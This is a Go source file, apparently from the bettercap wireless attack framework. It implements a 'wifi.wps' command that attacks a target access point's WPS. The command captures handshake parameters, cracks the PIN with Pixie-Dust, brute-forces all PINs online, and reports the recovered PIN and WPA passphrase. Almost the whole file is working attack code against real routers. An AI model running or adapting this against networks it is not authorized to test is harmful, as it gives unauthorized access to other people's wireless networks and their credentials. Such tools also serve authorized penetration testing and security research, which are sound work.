package wifi

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"strings"
	"time"

	"github.com/bettercap/bettercap/v2/core"
	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
	"github.com/bettercap/bettercap/v2/network"

	"github.com/gopacket/gopacket"
)

// wpsTarget is a resolved WPS attack target.
type wpsTarget struct {
	ssid       string
	bssid      net.HardwareAddr
	channel    int
	securityIE []byte
}

type wpsRunOptions struct {
	pinProvided bool
	pin         string
	captureOnly bool
	brute       bool
	mode        string
	stepTimeout time.Duration
}

// handleWPSCommand parses the wifi.wps command.
func (mod *WiFiModule) handleWPSCommand(cmd string) error {
	fields := strings.Fields(strings.TrimSpace(cmd))
	usage := "usage: wifi.wps <BSSID|ESSID> [PIN|empty|capture|brute] | wifi.wps stop"
	if len(fields) == 0 {
		return errors.New(usage)
	}
	if fields[0] == "stop" || fields[0] == "off" {
		mod.stopWPS()
		return nil
	}
	if len(fields) > 2 {
		return errors.New(usage)
	}

	targetName := fields[0]
	pinArg := ""
	if len(fields) == 2 {
		pinArg = fields[1]
	}
	opts := wpsRunOptions{}
	switch {
	case pinArg == "":
		// Pixie-Dust capture, solver and enrollment.
	case strings.EqualFold(pinArg, "empty"):
		opts.pinProvided = true
	case strings.EqualFold(pinArg, "capture"):
		opts.captureOnly = true
	case strings.EqualFold(pinArg, "brute") || strings.EqualFold(pinArg, "bruteforce"):
		opts.brute = true
	default:
		if err := wpa.ValidateWPSPIN(pinArg); err != nil {
			return err
		}
		opts.pinProvided = true
		opts.pin = pinArg
	}

	resolved, err := mod.resolveRawTarget(targetName)
	if err != nil {
		return err
	}
	target := &wpsTarget{
		ssid:       resolved.target.ESSID,
		bssid:      append(net.HardwareAddr{}, resolved.target.BSSID...),
		channel:    resolved.channel,
		securityIE: append([]byte{}, resolved.target.SecurityIE...),
	}

	var mode string
	var timeout int
	if err, mode = mod.StringParam("wifi.wps.mode"); err != nil {
		return err
	}
	if err, timeout = mod.IntParam("wifi.wps.timeout"); err != nil {
		return err
	}
	if timeout <= 0 {
		timeout = 5
	}
	opts.mode = mode
	opts.stepTimeout = time.Duration(timeout) * time.Second
	return mod.launchWPS(target, opts)
}

func (mod *WiFiModule) launchWPS(target *wpsTarget, opts wpsRunOptions) error {
	mod.lifecycle.Lock()
	mod.wpsMu.Lock()
	if mod.wpsCancel != nil {
		mod.wpsMu.Unlock()
		mod.lifecycle.Unlock()
		return errors.New("wifi.wps attack already running")
	}
	if mod.Running() {
		mod.wpsMu.Unlock()
		mod.lifecycle.Unlock()
		return errors.New("turn off wifi.recon first")
	}
	if mod.bruteforce.running.Load() {
		mod.wpsMu.Unlock()
		mod.lifecycle.Unlock()
		return errors.New("stop wifi.bruteforce first")
	}
	if mod.rogue.running.Load() {
		mod.wpsMu.Unlock()
		mod.lifecycle.Unlock()
		return errors.New("stop wifi.rogue first")
	}
	mod.saenguineMu.Lock()
	saenguineRunning := mod.saenguineCancel != nil
	mod.saenguineMu.Unlock()
	if saenguineRunning {
		mod.wpsMu.Unlock()
		mod.lifecycle.Unlock()
		return errors.New("stop wifi.saenguine first")
	}
	if err := mod.SetRunning(true, nil); err != nil {
		mod.wpsMu.Unlock()
		mod.lifecycle.Unlock()
		return err
	}
	ctx, cancel := context.WithCancel(context.Background())
	mod.wpsCancel = cancel
	mod.writes.Add(1)
	mod.wpsMu.Unlock()
	mod.lifecycle.Unlock()

	go func() {
		err := mod.runWPS(ctx, target, opts)
		mod.writes.Done()
		if err != nil && !errors.Is(err, context.Canceled) {
			mod.Error("wifi.wps: %v", err)
		}
		// Serialize clearing the running flag with Stop so a concurrent
		// wifi.recon off cannot see a half-stopped module.
		mod.lifecycle.Lock()
		mod.SetRunning(false, nil)
		mod.lifecycle.Unlock()
		mod.wpsMu.Lock()
		mod.wpsCancel = nil
		mod.wpsMu.Unlock()
	}()
	return nil
}

func (mod *WiFiModule) stopWPS() {
	mod.wpsMu.Lock()
	cancel := mod.wpsCancel
	mod.wpsMu.Unlock()
	if cancel != nil {
		cancel()
	}
}

// wpsRawSession owns the monitor handle, optional ACK shadow and reader used
// by a WPS run.
type wpsRawSession struct {
	mod        *WiFiModule
	tx         *rawTransport
	cancel     context.CancelFunc
	origIfName string
	staMAC     net.HardwareAddr
	origParam  string
	origIface  *network.Endpoint
	origPcap   time.Duration
}

func (mod *WiFiModule) openWPSRaw(target *wpsTarget) (*wpsRawSession, error) {
	if mod.source != "" {
		return nil, errors.New("wifi.wps requires a live Wi-Fi radio (wifi.source.file is set)")
	}

	origPcap := mod.pcapTimeout
	mod.pcapTimeout = 50 * time.Millisecond

	err, origParam := mod.StringParam("wifi.interface")
	if err != nil {
		mod.pcapTimeout = origPcap
		return nil, err
	}
	ifName := origParam
	if ifName == "" {
		ifName = mod.Session.Interface.Name()
	}
	origIfName := ifName
	origIface := mod.iface

	if phy := network.InterfacePhy(ifName); phy != "" && network.SupportsActiveMonitor(phy) {
		mod.Info("creating active monitor interface ...")
		if vif, err := mod.setupActiveMonitor(phy); err != nil {
			mod.Warning("could not create an active monitor interface: %v", err)
		} else {
			mod.Debug("using active monitor interface %s", vif)
			mod.Session.Env.Set("wifi.interface", vif)
			mod.activeMon = true
		}
	}

	cleanupOnErr := func() {
		if mod.ibssShadow {
			mod.teardownIBSSShadow()
			mod.ibssShadow = false
		}
		if mod.activeMon {
			mod.teardownActiveMonitor()
			mod.activeMon = false
		}
		mod.Session.Env.Set("wifi.interface", origParam)
		mod.pcapTimeout = origPcap
		mod.closeCaptureLocked()
	}

	// launchWPS marked the module running (so Stop/stopLocked waits for this
	// run), and Configure refuses to start an already running module.
	if err := mod.configureLocked(); err != nil {
		cleanupOnErr()
		return nil, err
	}
	actualName := mod.iface.Name()
	mod.unmanageNetworkManager(actualName)
	if err := mod.requiresInjection("wifi.wps"); err != nil {
		cleanupOnErr()
		return nil, err
	}
	mod.Debug("wps: raw session interface=%s orig=%s pcapTimeout=%v origPcap=%v", mod.iface.Name(), origParam, mod.pcapTimeout, origPcap)

	ctx, cancel := context.WithCancel(context.Background())
	rx := make(chan gopacket.Packet, 1024)
	tx := &rawTransport{mod: mod, rx: rx}
	sess := &wpsRawSession{
		mod:        mod,
		tx:         tx,
		cancel:     cancel,
		origIfName: origIfName,
		origParam:  origParam,
		origIface:  origIface,
		origPcap:   origPcap,
	}

	// reader stops when the run context is cancelled or the handle closes.
	mod.startRawReaderTo(rx, func() bool {
		select {
		case <-ctx.Done():
			return false
		default:
			return true
		}
	})

	staMAC := append(net.HardwareAddr{}, mod.iface.HW...)
	if !mod.activeMon {
		if shadowMAC, err := mod.setupWPSIBSSShadow(target.channel); err != nil {
			mod.Warning("could not create the IBSS shadow interface: %v", err)
			mod.Warning("APs that require acknowledged associations may not respond; use an ath9k_htc/mt76 adapter or the wpa_supplicant backend")
		} else {
			mod.ibssShadow = true
			staMAC = shadowMAC
		}
	}

	// Tune the monitor/phy to the target channel (the IBSS shadow pins it).
	if mod.ibssShadow {
		// joinIBSSShadow already moved the phy to target.channel.
		if mod.ibssShadowChannel != target.channel {
			if err := mod.joinIBSSShadow(target.channel, nil); err != nil {
				mod.Warning("could not join the IBSS shadow on channel %d: %v", target.channel, err)
			}
		}
	} else if network.IsUserlandSpec(mod.iface.Name()) {
		if err := mod.radio.SetChannel(network.Dot11Chan2Freq(target.channel)); err != nil {
			mod.Warning("could not tune radio to channel %d: %v", target.channel, err)
		}
	} else if network.GetInterfaceLiveChannel(mod.iface.Name()) != target.channel {
		if err := network.SetInterfaceChannel(mod.iface.Name(), target.channel); err != nil {
			mod.Warning("could not tune %s to channel %d: %v", mod.iface.Name(), target.channel, err)
		}
	}
	sess.staMAC = staMAC
	mod.Debug("wps: STA MAC %s, channel %d, shadow=%v activeMon=%v", staMAC, target.channel, mod.ibssShadow, mod.activeMon)
	mod.State.Store("channel", target.channel)
	return sess, nil
}

// setupWPSIBSSShadow creates an IBSS shadow with its own MAC and joins the
// target channel without changing the monitor interface's MAC address. The
// WPS Registrar then uses the shadow MAC as its station address so the
// hardware acknowledges the AP's replies while the monitor interface only
// injects and captures.
func (mod *WiFiModule) setupWPSIBSSShadow(channel int) (net.HardwareAddr, error) {
	phy := network.InterfacePhy(mod.iface.Name())
	if phy == "" {
		return nil, fmt.Errorf("could not determine the phy of %s", mod.iface.Name())
	}
	mod.Info("creating IBSS shadow interface to handle AP acknowledgements ...")
	mod.execLog("iw", "dev", ibssShadowName, "del")
	if out, err := core.Exec("iw", []string{"phy", phy, "interface", "add", ibssShadowName, "type", "ibss"}); err != nil {
		return nil, fmt.Errorf("could not create IBSS interface: iw: out=%s err=%v", out, err)
	}
	mod.unmanageNetworkManager(ibssShadowName)
	mod.ibssShadowOrigMAC = nil // do not rewrite the monitor interface MAC
	mod.Debug("waiting for NetworkManager to settle on %s ...", ibssShadowName)
	time.Sleep(1500 * time.Millisecond)
	mac := mod.stabilizeIBSSShadow()
	if mac == nil {
		mod.teardownIBSSShadow()
		return nil, fmt.Errorf("could not read %s MAC address", ibssShadowName)
	}
	mod.execLog("ip", "link", "set", ibssShadowName, "up")
	if err := mod.joinIBSSShadow(channel, nil); err != nil {
		mod.teardownIBSSShadow()
		return nil, err
	}
	return mac, nil
}

func (s *wpsRawSession) close() {
	mod := s.mod
	if s.cancel != nil {
		s.cancel()
	}
	if mod.handle != nil {
		mod.handle.Close()
		mod.handle = nil
	}
	if mod.radio != nil {
		_ = mod.radio.Close()
		mod.radio = nil
	}
	// Wait for the reader goroutine to observe the closed handle.
	mod.reads.Wait()

	if mod.ibssShadow {
		mod.teardownIBSSShadow()
		mod.ibssShadow = false
	}
	if mod.activeMon {
		mod.teardownActiveMonitor()
		mod.activeMon = false
		if s.origIface != nil {
			mod.iface = s.origIface
		}
	}
	mod.remanageNetworkManager(s.origIfName)
	if _, current := mod.Session.Env.Get("wifi.interface"); current != s.origParam {
		mod.Session.Env.Set("wifi.interface", s.origParam)
	}
	mod.pcapTimeout = s.origPcap
}

func (mod *WiFiModule) runWPS(ctx context.Context, target *wpsTarget, opts wpsRunOptions) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	raw, err := mod.openWPSRaw(target)
	if err != nil {
		return err
	}
	defer raw.close()

	client := &wpa.WPSClient{
		STA:        append(net.HardwareAddr{}, raw.staMAC...),
		Tx:         raw.tx,
		BSSID:      append(net.HardwareAddr{}, target.bssid...),
		ESSID:      target.ssid,
		SecurityIE: append([]byte{}, target.securityIE...),
		Log:        mod.Debug,
	}

	if opts.brute {
		var retries, delayMs, lockDelay, progressEvery int
		if err, retries = mod.IntParam("wifi.wps.brute.retries"); err != nil {
			return err
		}
		if err, delayMs = mod.IntParam("wifi.wps.brute.delay"); err != nil {
			return err
		}
		if err, lockDelay = mod.IntParam("wifi.wps.brute.lock_delay"); err != nil {
			return err
		}
		if err, progressEvery = mod.IntParam("wifi.wps.brute.progress"); err != nil {
			return err
		}
		if retries < 0 {
			retries = 0
		}
		if delayMs < 0 {
			delayMs = 0
		}
		if lockDelay < 0 {
			lockDelay = 0
		}
		if progressEvery < 0 {
			progressEvery = 0
		}
		bruteOpts := wpa.WPSBruteOptions{
			Retries:       retries,
			Delay:         time.Duration(delayMs) * time.Millisecond,
			LockDelay:     time.Duration(lockDelay) * time.Second,
			ProgressEvery: progressEvery,
			Log: func(format string, args ...any) {
				mod.Info(format, args...)
			},
			OnProgress: func(phase string, index, total, attempts int, candidate string, elapsed time.Duration) {
				mod.State.Store("wps.brute.phase", phase)
				mod.State.Store("wps.brute.index", index)
				mod.State.Store("wps.brute.total", total)
				mod.State.Store("wps.brute.attempts", attempts)
				if phase == "first-found" {
					mod.State.Store("wps.brute.first_half", candidate)
					mod.State.Store("wps.brute.progress", 100.0*float64(index)/float64(total))
					return
				}
				phaseLabel := phase + " half"
				pct := 100.0 * float64(index) / float64(total)
				rate := 0.0
				if elapsed > 0 {
					rate = float64(attempts) / elapsed.Seconds()
				}
				mod.State.Store("wps.brute.progress", pct)
				mod.State.Store("wps.brute.rate", rate)
				mod.Info("wifi.wps: brute forcing PIN %s: %d/%d (%.2f%%), %d attempts, %.2f attempts/s",
					phaseLabel, index, total, pct, attempts, rate)
			},
		}
		mod.Info("wifi.wps: starting online exhaustive PIN brute force on %s (%s): up to 11000 candidates", target.ssid, target.bssid)
		res, err := client.BrutePIN(ctx, opts.stepTimeout, bruteOpts)
		if err != nil {
			return err
		}
		mod.reportWPSResult(target, res, "bruteforce", "", 0)
		return nil
	}

	if opts.pinProvided {
		mod.Info("wifi.wps: enrolling on %s (%s) with supplied PIN", target.ssid, target.bssid)
		res, err := client.Enroll(ctx, opts.pin, opts.stepTimeout)
		if err != nil {
			return err
		}
		mod.reportWPSResult(target, res, "supplied", "", 0)
		return nil
	}

	mod.Info("wifi.wps: capturing M1-M3 from %s (%s), channel %d", target.ssid, target.bssid, target.channel)
	capture, err := client.Capture(ctx, opts.stepTimeout)
	if err != nil {
		return err
	}
	report := map[string]any{
		"bssid":   target.bssid.String(),
		"essid":   target.ssid,
		"pke":     fmt.Sprintf("%x", capture.PKE),
		"pkr":     fmt.Sprintf("%x", capture.PKR),
		"e_nonce": fmt.Sprintf("%x", capture.ENonce),
		"r_nonce": fmt.Sprintf("%x", capture.RNonce),
		"authkey": fmt.Sprintf("%x", capture.AuthKey),
		"e_hash1": fmt.Sprintf("%x", capture.EHash1),
		"e_hash2": fmt.Sprintf("%x", capture.EHash2),
	}
	if opts.captureOnly {
		mod.Info("wifi.wps: captured M1-M3 parameters: %s", mustJSON(report))
		mod.State.Store("wps.capture", report)
		return nil
	}

	mod.Info("wifi.wps: M1-M3 captured, running Pixie-Dust PIN recovery (mode %s) ...", opts.mode)
	pixieInput := wpa.PixieInput{
		PKE:     capture.PKE,
		PKR:     capture.PKR,
		EHash1:  capture.EHash1,
		EHash2:  capture.EHash2,
		AuthKey: capture.AuthKey,
		ENonce:  capture.ENonce,
		RNonce:  capture.RNonce,
		BSSID:   capture.BSSID,
		Mode:    opts.mode,
		Log:     mod.Debug,
	}
	pixie, err := wpa.CrackPixieDust(ctx, pixieInput)
	if err != nil {
		if errors.Is(err, wpa.ErrPixieNotFound) {
			mod.Info("wifi.wps: Pixie-Dust failed for %s (%s); captured parameters: %s", target.ssid, target.bssid, mustJSON(report))
		}
		return err
	}
	mod.Info("wifi.wps: recovered WPS PIN %q (mode %s)", displayWPSCapturePin(pixie.PIN), pixie.Mode)

	// A fresh association is needed to run M4-M8 with the recovered PIN;
	// Capture deauthenticated the previous session.
	client = &wpa.WPSClient{
		STA:        append(net.HardwareAddr{}, raw.staMAC...),
		Tx:         raw.tx,
		BSSID:      append(net.HardwareAddr{}, target.bssid...),
		ESSID:      target.ssid,
		SecurityIE: append([]byte{}, target.securityIE...),
		Log:        mod.Debug,
	}
	res, err := client.Enroll(ctx, pixie.PIN, opts.stepTimeout)
	if err != nil {
		return fmt.Errorf("PIN %s recovered but enrollment failed: %w", displayWPSCapturePin(pixie.PIN), err)
	}
	mod.reportWPSResult(target, res, "pixie", pixie.Mode, pixie.Seed)
	return nil
}

func displayWPSCapturePin(pin string) string {
	if pin == "" {
		return "<empty>"
	}
	return pin
}

func mustJSON(v any) string {
	data, err := json.Marshal(v)
	if err != nil {
		return fmt.Sprintf("%v", v)
	}
	return string(data)
}

func (mod *WiFiModule) reportWPSResult(target *wpsTarget, res *wpa.WPSResult, source, mode string, seed uint32) {
	event := WPSResultEvent{
		BSSID:     target.bssid.String(),
		ESSID:     res.SSID,
		PIN:       res.PIN,
		PSK:       res.PSK,
		PINSource: source,
		Mode:      mode,
		Seed:      seed,
		AuthType:  res.AuthType,
		EncrType:  res.EncrType,
	}
	if event.ESSID == "" {
		event.ESSID = target.ssid
	}
	mod.State.Store("wps.result", event)
	mod.Session.Events.Add("wifi.wps.result", event)
	mod.Info("wifi.wps: success on %s (%s): PIN=%s WPA-PSK=%s", event.ESSID, event.BSSID, displayWPSCapturePin(event.PIN), event.PSK)
}
